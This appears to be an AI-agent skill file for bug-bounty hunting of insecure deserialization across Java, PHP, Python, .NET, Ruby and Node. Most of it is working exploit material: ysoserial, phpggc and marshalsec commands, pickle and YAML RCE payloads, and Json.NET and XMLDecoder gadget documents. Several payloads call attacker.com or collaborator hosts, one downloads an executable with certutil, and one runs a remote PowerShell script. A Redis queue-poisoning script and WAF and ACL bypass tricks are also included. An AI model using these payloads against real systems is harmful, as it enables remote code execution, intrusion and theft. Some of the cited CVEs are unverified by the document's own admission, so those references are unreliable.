---
name: hunt-deserialization
description: Hunt Insecure Deserialization — Java gadget chains (ysoserial), PHP object injection (phpggc), Python pickle RCE, .NET BinaryFormatter, Ruby Marshal.load, JNDI/Log4Shell. RCE via deserialization is almost always Critical. Use when target runs Java, PHP serialization, Python pickle, .NET, or Ruby on Rails.
sources: hackerone_public, orange_tsai, portswigger_research
report_count: 24
---

# HUNT-DESERIALIZATION — Insecure Deserialization

## Crown Jewel Targets

Deserialization bugs are almost always Critical — they lead directly to RCE without prerequisite conditions.

**Highest-value chains:**
- **Java ysoserial gadget chains** — CommonsCollections, Spring, JNDI, Groovy gadgets → full OS command execution
- **PHP Object Injection** — `__wakeup` / `__destruct` magic methods → file write / RCE
- **Python pickle** — `pickle.loads(attacker_data)` → `__reduce__` → `os.system('id')`
- **.NET BinaryFormatter** — TypeConfuseDelegate gadget chain → RCE
- **Ruby Marshal.load** — Gem::Requirement, Gem::Installer gadgets → RCE
- **JNDI injection** — Log4Shell pattern: `${jndi:ldap://attacker/a}` → class load → RCE

---

## Attack Surface Signals

### Detection Patterns
```bash
# Java serialized objects start with AC ED 00 05 (hex) or rO0A (base64)
echo "rO0ABXQ=" | base64 -d | xxd | head -1  # shows: ac ed 00 05

# PHP serialization: O:8:"stdClass":0:{}
# Python pickle: starts with \x80\x04 (protocol 4) or \x80\x02

# Apache Shiro: rememberMe cookie present
curl -sI https://$TARGET/ | grep -i "Set-Cookie.*rememberMe"

# Log4j: test user-controlled fields for JNDI interpolation
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/a}' https://$TARGET/
```

### Header / Cookie Signals
```
Content-Type: application/x-java-serialized-object
Cookie containing rO0= prefix (Java base64 serialized)
Cookie: rememberMe= (Apache Shiro)
Cookie: _VIEWSTATE (ASP.NET ViewState without encryption)
Endpoints: /remoting/, /invoker/, /jmx-console/, /wls-wsat/
```

---

## Step-by-Step Hunting Methodology

### Phase 1 — Java Deserialization (ysoserial)
```bash
# Install ysoserial
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar

# Generate OOB detection payload
java -jar ysoserial-all.jar CommonsCollections6 \
  'curl http://COLLAB_HOST/ysoserial' | base64 -w0

# Send as body or cookie
java -jar ysoserial-all.jar CommonsCollections6 'id > /tmp/pwned' | base64 | \
  curl -s https://$TARGET/wls-wsat/CoordinatorPortType \
    -H "Content-Type: application/x-java-serialized-object" \
    --data-binary @-

# Apache Shiro exploit (default AES key)
python3 shiro_exploit.py -u https://$TARGET/ -c "id"
```

Match the gadget chain to libraries on the target classpath: `CommonsCollections1` (commons-collections 3.1, JDK < 8u72), `CommonsCollections5/7` (later JDKs / `Hashtable` entry point that dodges some `ObjectInputFilter` rules), `Spring1`, `Hibernate1`, `CommonsBeanutils1` (shaded into many apps). `URLDNS` and `JRMPClient` are the blind-confirm/redirect chains — see the detection discipline in the Validation Gate below.

### Phase 2 — PHP Object Injection
```bash
# Find unserialize() calls in source
grep -r "unserialize(" --include="*.php" .

# Inject test: O:8:"stdClass":1:{s:4:"test";s:5:"value";}
# Send in cookie, POST param, or hidden form field
# If error changes → deserialization confirmed

# Craft gadget chain using phpggc
git clone https://github.com/ambionics/phpggc
php phpggc -l  # list chains
php phpggc Laravel/RCE5 system id | base64
```

### Phase 3 — Python Pickle
```bash
# Generate OOB payload
python3 -c "
import pickle, os, base64
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
"

# Send as cookie or POST body
curl -s https://$TARGET/api/load-model \
  -H "Content-Type: application/octet-stream" \
  --data-binary @payload.pkl
```

### Phase 3b — PHP phar://, Python YAML, Node deserialization
- **PHP phar:// (no `unserialize()` call)** — any filesystem function (`file_exists`/`fopen`/`getimagesize`) on a `phar://` path deserializes the archive metadata -> object injection with zero `unserialize()` in code.
  ```bash
  phpggc -p phar -o poly.jpg Monolog/RCE1 system id   # valid-image + phar polyglot
  # then reach  phar://uploads/poly.jpg/x  via any fs call
  ```
- **Python `yaml.load()` (CVE-2017-18342)** — pre-5.1 default-unsafe:
  `!!python/object/apply:os.system ['curl http://$COLLAB/yaml']`
- **Node `node-serialize` (CVE-2017-5941)** — IIFE marker in any field passed to `unserialize()`:
  `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://$COLLAB/node')}()"}`

### Phase 4 — .NET ViewState
```bash
# Check if ViewState is unsigned (MAC disabled)
# Look for __VIEWSTATE in HTML source without __VIEWSTATEMAC

# YSoSerial.Net
dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" -o base64
```

### Phase 5 — Log4Shell / JNDI
```bash
# Test all user-controlled inputs
COLLAB="COLLAB_HOST"
for HEADER in "User-Agent" "X-Forwarded-For" "Referer" "X-Api-Version" "Accept-Language"; do
  curl -s https://$TARGET/ -H "$HEADER: \${jndi:dns://$COLLAB/$HEADER}" &
done

# Test POST body fields
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"username\": \"\${jndi:ldap://$COLLAB/a}\"}"
```

### Phase 6 — Ruby Marshal
```bash
# Look for Marshal.load in source
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .

# Gem::Requirement gadget chain via marshalable objects
# Use ruby-advisory-db gadgets
```

---

## Chain Table

| Deserialization signal | Chain to | Impact |
|-----------------------|----------|--------|
| Any deser RCE | /etc/passwd + id output | Prove arbitrary command execution |
| RCE as low-privilege user | Find SUID binaries / sudo rules | Privilege escalation → root |
| Blind RCE (OOB callback) | DNS callback → confirm exec | Sufficient for Critical PoC |
| Log4Shell | LDAP → JNDI → class load | Full RCE on JVM process |

---

## Automation
```bash
# OOB listener
interactsh-client -v -n 5

# JNDI exploit kit
git clone https://github.com/pimps/JNDI-Exploit-Kit
```

---

## High-Value Sinks (polymorphic typing, JMX/RMI, infra & WAF bypass)

The strongest material in this skill — the sinks most often missed because they aren't a raw `AC ED` blob.

### Polymorphic / typed-JSON sinks (Java) — XMLDecoder, XStream, Jackson

```java
// Direct ObjectInputStream usage
ObjectInputStream ois = new ObjectInputStream(inputStream);
Object obj = ois.readObject();

// XMLDecoder -- equally dangerous, often overlooked (WebLogic /wls-wsat sink)
XMLDecoder decoder = new XMLDecoder(inputStream);
Object obj = decoder.readObject();

// XStream without allowlist
XStream xstream = new XStream();
Object obj = xstream.fromXML(userInput);

// Jackson polymorphic typing -- CVE-2017-7525 and successors
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();

// Jackson @JsonTypeInfo on base class
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)
public abstract class BaseCommand { }
```

When `enableDefaultTyping()` or `@JsonTypeInfo(use = Id.CLASS)` is active, you supply a JSON array
naming the class to instantiate. `JdbcRowSetImpl` is the canonical CVE-2017-7525 gadget (JNDI → RCE):

```json
["com.sun.rowset.JdbcRowSetImpl",
 {"dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}]
```

Jackson maintainers continuously add classes to a denylist. Check the target's version against known
bypass beans: `org.apache.ibatis.datasource.jndi.JndiDataSourceFactory`,
`com.caucho.config.types.ResourceRef`, and similar JNDI-capable types.

### JMX / RMI deserialization

JMX and RMI registries accept serialized objects over the wire and are frequently exposed without
authentication on internal networks (default port 1099).

```bash
# Scan for RMI registries
nmap -sV -p 1099,1098,9010,9011 --script rmi-dumpregistry TARGET

# marshalsec: exploit RMI/JNDI
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer \
  "http://attacker.com:8080/#ExploitClass" 1099
```

### Kubernetes admission webhooks

Admission controllers deserialize `AdmissionReview` JSON. A webhook that passes annotation or label
values from the admission request to an unsafe deserializer creates a cluster-level RCE vector — the
payload executes in the webhook's context, which typically holds elevated cluster permissions.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: test-pod
  annotations:
    config-data: "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH..."
spec:
  containers:
  - name: test
    image: nginx
```

### Message-queue / Celery-Redis consumer poisoning

Applications consuming from Kafka, RabbitMQ, SQS, or Redis often blindly deserialize message payloads.
Producer access lets you poison every consumer.

```python
import redis, pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

r = redis.Redis(host='target-redis', port=6379)
r.lpush('celery', pickle.dumps({
    'body': pickle.dumps(Exploit()),
    'content-type': 'application/x-python-serialize',
}))
```

### Serverless S3 / SNS / SQS event triggers

Serverless functions deserializing event payloads are vulnerable when the event source is
attacker-controllable (e.g., a public upload bucket).

```python
def handler(event, context):
    obj = s3.get_object(Bucket=event['Records'][0]['s3']['bucket']['name'],
                        Key=event['Records'][0]['s3']['object']['key'])
    data = pickle.loads(obj['Body'].read())  # RCE if attacker uploads to bucket
```

### WAF / filter bypass + content-type switch

```bash
# Double Base64 -- changes byte pattern
cat payload.bin | base64 | base64 > double_encoded.txt
# Gzip before Base64 -- entirely different pattern
gzip -c payload.bin | base64 > compressed_payload.txt
# URL encoding
cat payload.bin | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.buffer.read()))"
# Unicode-escape ASCII in a JSON $type to \uXXXX; or split params some apps concat before deser
```

Switch the delivery format to dodge format-specific WAF rules — e.g. an `x-java-serialized-object`
blob becomes an `XMLDecoder` document:

```xml
<?xml version="1.0"?>
<java class="java.beans.XMLDecoder">
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec">
      <string>curl http://attacker.com/callback</string>
    </void>
  </object>
</java>
```

---

## Techniques From Researcher Blogs

### Java Hessian/Burlap deserialization → JNDI → RCE, and bypassing the 2018 JNDI patch
Source: https://blog.orange.tw/posts/2020-09-how-i-hacked-facebook-again-mobileiron-mdm-rce/

Hessian/Burlap is a *second* Java serialization format (not `AC ED`) — a `Content-Type: x-application/hessian` or any web-service endpoint that eats binary blobs is a sink even when native Java deser is locked down. Reconstructing a `HashMap` triggers `equals()`/`hashCode()`, and `XString` triggers `toString()`, driving marshalsec gadgets: **Apache XBean, Caucho Resin, Spring AOP** (→ JNDI injection) and **ROME EqualsBean/ToStringBean** (→ direct RCE). Build with `marshalsec`.

- **Reach a "management-only"/blocked deser endpoint via reverse-proxy path-normalization.** Apache/nginx ACLs that block `/app/services/` are bypassed by `/app/.;/services/someService` — Tomcat treats `.;/` as a path segment, the fronting proxy doesn't (the "breaking parser logic" trick, also used in F5 BIG-IP TMUI RCE). Always re-try a 403'd sink with `/.;/`, `/..;/`, `;/`, and `%2e` variants.
- **JNDI injection still works after Java 8u181** (`trustURLCodebase=false` blocks remote class load): redirect the Naming Reference to a **local-classpath** gadget — Tomcat `BeanFactory` → `ELProcessor`, or Groovy `GroovyShell`/`ParseClass`. No outbound connection needed, which is decisive when the target blocks egress (Facebook's outbound filtering killed the remote-codebase path).
- **Outdated *internal* libraries are gadget enablers.** MobileIron bundled Groovy 1.5.6, predating CVE-2015-3253's `readResolve()`/`ALLOW_RESOLVE` guard, re-enabling `MethodClosure` as a gadget. Grep bundled JARs for ancient versions — a "harmless" internal dependency missing a 2015 mitigation can be the entire exploit.

### PHP object injection: break the integrity check first, then POP-chain (plus phar / UAF fallbacks)
Source: https://blog.orange.tw/posts/2021-02-a-journey-combining-web-and-binary-exploitation/ · https://blog.orange.tw/posts/2025-08-the-art-of-php-en/
(Both posts are summary-only on the live blog — full detail lives in the slides/Phrack #72; primitives below are the standard PHP object-injection internals the posts build on.)

When serialized PHP is HMAC/secret-protected, defeat the guard before reaching for a gadget:
- **Type-juggle the integrity check.** A loose `==` comparison of the signature (or a "magic hash" `0e[0-9]+` treated as numeric `0`) lets you forge/bypass the secret protecting the blob — crack it, then feed your own object. Test any `==` on a hash/token; force it with `0e`-prefixed values or array-vs-string type confusion. (Orange cracked a PHPWind secret key exactly this way.)
- **POP chain (property-oriented programming).** With `unserialize()` (or phar) reachable, chain magic methods: `__wakeup`/`__destruct` as the entry trigger → `__toString`/`__call`/`__get` as pivots → a method that reaches file write / `include` / `call_user_func` / `system`. Enumerate with `phpggc -l`; generate `phpggc <Framework>/RCE<n> system id`.
- **phar:// — no `unserialize()` needed.** Any filesystem function (`file_exists`/`fopen`/`getimagesize`/`md5_file`) on an attacker-controlled path deserializes archive metadata: `phpggc -p phar -o poly.jpg Monolog/RCE1 system id`, upload as an image, then reach `phar://uploads/poly.jpg/x`.
- **Memory-corruption fallback.** When no POP gadget exists, a PHP `unserialize()` use-after-free (e.g. CVE-2015-0273) is itself an RCE primitive — buildable blindly against an unknown heap. Advanced / last resort.

### Cheap wins before the gadget chain (any format)
Source: https://portswigger.net/web-security/deserialization

Try these before weaponizing a full chain: (1) **modify object attributes** in the serialized blob (flip `isAdmin`/role, change `price`/`id`) — often an authz/logic bug needing no gadget; (2) **tamper data types** (swap a class, int↔string) to trigger unexpected branches; (3) **swap in a different class** the app also loads. PHP format for hand-editing: `O:<len>:"Class":<n>:{<props>}`, `s:<len>:"str"`, `i:<int>`, `b:<0|1>`, `a:<n>:{...}` — fix every length prefix or deserialization aborts.

---

## Validation Gate

Model this on `hunt-rce` Gate 0 — a serialized blob that "errors differently" is a signal, not a finding.

**1. Code-exec vs file-write-only — what can the attacker DO right now?**
Prove one of: command output (`id`/`whoami`) returned or captured, or a DNS/HTTP callback from the
target to your host. A gadget that only writes a file, triggers a different error, or reaches a
deserializer without a usable gadget on the classpath is NOT RCE — downgrade it. `URLDNS`/`JRMPClient`
confirm reachability, not execution; escalate to a code-exec chain (CC/Spring/Hibernate/Jackson) before
claiming Critical.

**2. Unique OOB marker.** Every blind payload carries a unique Collaborator/DNS subdomain
(`deser-<random>.oast`) so the callback is attributable to YOUR blob and not background scanning. The
User-Agent / source of the hit should match a server-side fetch, not your own client.

**3. Dedup against the already-reported CVE'd endpoint.** Before filing, confirm the sink is not the
same product/CVE/endpoint already disclosed on the program (e.g. a known WebLogic `/wls-wsat`,
Shiro `rememberMe`, or Telerik `DialogHandler`). If it is a known CVE, the finding is the *exposure on
this asset*, not a novel bug — file it accordingly and avoid duplicate inflation.

✅ DNS/HTTP callback from COLLAB host with a unique marker: blind deserialization confirmed
✅ Command output in response: full RCE confirmed

**Severity:** Almost always **Critical** — RCE with server process privileges — once code-exec (not
mere file-write/reachability) is demonstrated.

---

## Additional techniques (merged from claude-red (MIT), 2026-09-14)

> THIRD-PARTY CONTENT, merged additively. Trimmed 2026-10: the triple-duplicated basics (pickle
> `__reduce__`, `yaml.load` apply, node-serialize IIFE, phpggc Laravel/Monolog + phar polyglot,
> ysoserial/phpggc intro) were removed — they are covered in the Phases and Researcher-Blog
> sections above — and the strongest sinks (polymorphic typing, JMX/RMI, K8s/MQ/serverless, WAF
> bypass) were promoted into the main body. What remains below is the additive .NET and
> language-gadget detail. Some blocks cite CVEs that were NOT independently verified — check any
> CVE before it reaches a report.

### Identifying Sinks (.NET)

```csharp
// BinaryFormatter -- deprecated, always dangerous
BinaryFormatter formatter = new BinaryFormatter();
object obj = formatter.Deserialize(stream);

// SoapFormatter / NetDataContractSerializer -- equally dangerous, less common

// LosFormatter -- used in ViewState
LosFormatter los = new LosFormatter();
object obj = los.Deserialize(viewStateString);

// Json.NET with TypeNameHandling != None
JsonConvert.DeserializeObject<object>(json, new JsonSerializerSettings {
    TypeNameHandling = TypeNameHandling.All  // or Objects, Arrays, Auto
});
```

### ysoserial.net Payloads

```powershell
# TypeConfuseDelegate -- broad .NET coverage
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "ping attacker.com"
# WindowsIdentity -- when TypeConfuseDelegate is blocked
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -c "certutil -urlcache -split -f http://attacker.com/s.exe C:\Temp\s.exe"
# TextFormattingRunProperties -- targets WPF/XAML
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "calc.exe"
# PSObject -- PowerShell-specific
ysoserial.exe -g PSObject -f BinaryFormatter -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/ps.ps1')"
# Json.NET TypeNameHandling
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cmd /c whoami > C:\proof.txt"
# Base64 output for ViewState or cookie injection
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "ping attacker.com" -o base64
```

### ViewState Exploitation

ASP.NET ViewState is a serialized hidden form field. When MAC validation is disabled
or the machine key is known, you inject a gadget chain directly.

```bash
# If machine key is known (web.config disclosure, default keys):
ysoserial.exe -p ViewState \
  -g TextFormattingRunProperties \
  -c "powershell -enc BASE64CMD" \
  --validationalg="SHA1" \
  --validationkey="KNOWN_KEY" \
  --generator="GENERATOR_VALUE" \
  --path="/target/page.aspx" \
  --islegacy
```

### Json.NET TypeNameHandling

When `TypeNameHandling` is not `None`, the `$type` property controls instantiation.

```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c whoami"]
  },
  "ObjectInstance": {"$type": "System.Diagnostics.Process, System"}
}
```

### Other Python vectors

```python
import shelve   # Uses pickle internally -- RCE on shelve.open() of attacker-controlled .db
import marshal  # Code object injection via marshal.loads()
import jsonpickle  # Third-party, same risks as pickle via jsonpickle.decode()
```

### funcster (Node)

```javascript
// funcster deserializes via new Function() constructor
{"__js_function": "function(){return require('child_process').execSync('id').toString()}"}
```

Look for `_$$ND_FUNC$$_` and `__js_function` in cookies, session tokens, and request bodies.

### Ruby Marshal.load gadgets

```ruby
# Gem::Requirement chain (Ruby 2.x) / Gem::Installer (varies by version)
# ERB template execution chain
require 'erb'
class Exploit
  def initialize
    @template = "<%= `id` %>"
  end
end
payload = Marshal.dump(exploit_chain)
encoded = Base64.strict_encode64(payload)
```

### Ruby YAML.load gadgets

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
       read: 0
       header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
       socket: &1 !ruby/object:Gem::RequestSet
           sets: !ruby/object:Net::WriteAdapter
               socket: !ruby/module 'Kernel'
               method_id: :system
           git_set: "curl http://attacker.com/callback"
       method_id: :resolve
```

Rails session cookies before 5.2 used signed but not encrypted Marshal data. With
the `secret_key_base`, you forge session cookies containing gadget chains.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### React2Shell: JavaScript deserialization RCE — CVE-2025-55182 (2025)
- **What:** Universal deserialization-to-RCE in JavaScript via React server-side rendering pipelines
- **When to use:** target uses React SSR, Next.js, or any JS framework with server-side component hydration
- **Key insight:** JS `toString` gadget chains can be abused in deserialization contexts to achieve code execution — previously considered impossible in JS
- URL: https://react2shell.com/

### Ruby 3.4 Universal RCE Gadget Chain (2024)
- **What:** New universal deserialization gadget chain for Ruby 3.4, bypassing SafeMarshal protections
- **When to use:** target runs Ruby 3.4+ (Rails, Sinatra, any Marshal.load sink)
- **Key insight:** `Gem::SafeMarshal` escape allows crafting payloads that bypass Ruby's built-in deserialization protections introduced to block older chains
- URL: https://nastystereo.com/security/ruby-3.4-deserialization.html

### Exploiting Hardened .NET Deserialization (2023, #2 top-10)
- **What:** Bypasses for hardened .NET deserialization — when `TypeNameHandling` is restricted or binders are in place
- **When to use:** target is .NET with custom `SerializationBinder` or restricted `TypeNameHandling`
- **Key insight:** Binder bypass via intermediate types that the binder allows but that themselves trigger dangerous deserialization of attacker-controlled nested types
- URL: https://github.com/thezdi/presentations/blob/main/2023_Hexacon/whitepaper-net-deser.pdf

### Bypassing .NET Serialization Binders (2022, #5 top-10)
- **What:** Systematic approach to defeating custom .NET serialization binders
- **When to use:** .NET app blocks known gadget types via SerializationBinder
- **Key insight:** Type resolution order and assembly-qualified name tricks let attacker types slip past binder allow-lists
- URL: https://codewhitesec.blogspot.com/2022/06/bypassing-dotnet-serialization-binders.html

### JSON Interoperability Vulnerabilities (2021, #7 top-10)
- **What:** Parser differentials between JSON libraries cause deserialization of unexpected types
- **When to use:** target chain involves multiple JSON parsers (e.g. API gateway parses JSON differently from backend)
- **Key insight:** duplicate keys, encoding tricks, and type coercion differences between JSON parsers let payloads bypass front-end validation but execute on the backend deserializer
- URL: https://bishopfox.com/blog/json-interoperability-vulnerabilities

### ViewState: the unpatchable IIS forever-day (2024)
- **What:** ASP.NET ViewState deserialization actively exploited in the wild — machine key theft → RCE
- **When to use:** any IIS / ASP.NET WebForms target with ViewState enabled
- **Key insight:** if `machineKey` is leaked (web.config exposure, GitHub dork, error page), ViewState becomes an unauthenticated RCE vector that Microsoft cannot fully patch without breaking the framework
- URL: https://zeroed.tech/blog/viewstate-the-unpatchable-iis-forever-day-being-actively-exploited/

### Nested deserialization → XXE: Magento CVE-2024-34102 (2024)
- **What:** Chain nested XML deserialization to XXE in Magento/Adobe Commerce for pre-auth RCE
- **When to use:** Magento/Adobe Commerce targets, or any app with nested XML→object deserialization
- **Key insight:** outer deserializer produces an object that triggers a second deserializer on attacker-controlled data — the inner one lacks protections the outer one enforces
- URL: https://www.assetnote.io/resources/research/why-nested-deserialization-is-harmful-magento-xxe-cve-2024-34102

### PowerShell CLIXML Deserialization (2024)
- **What:** Attack surface in PowerShell's CLIXML deserialization format — used by remoting and `Import-Clixml`
- **When to use:** Windows targets with PowerShell remoting, Exchange, SCCM, or any .NET app consuming CLIXML
- **Key insight:** CLIXML type restoration can instantiate arbitrary .NET types when ConstrainedLanguage mode isn't active
- URL: https://www.truesec.com/hub/blog/attacking-powershell-clixml-deserialization

### Leaking ObjRefs to exploit .NET Remoting over HTTP (2024)
- **What:** Leak .NET Remoting ObjRef URIs to achieve RCE on services exposed over HTTP
- **When to use:** target exposes .NET Remoting endpoints (common in legacy enterprise apps)
- **Key insight:** HTTP responses from .NET Remoting services leak ObjRef data that can be weaponized without needing direct binary protocol access
- URL: https://code-white.com/blog/leaking-objrefs-to-exploit-http-dotnet-remoting/

---
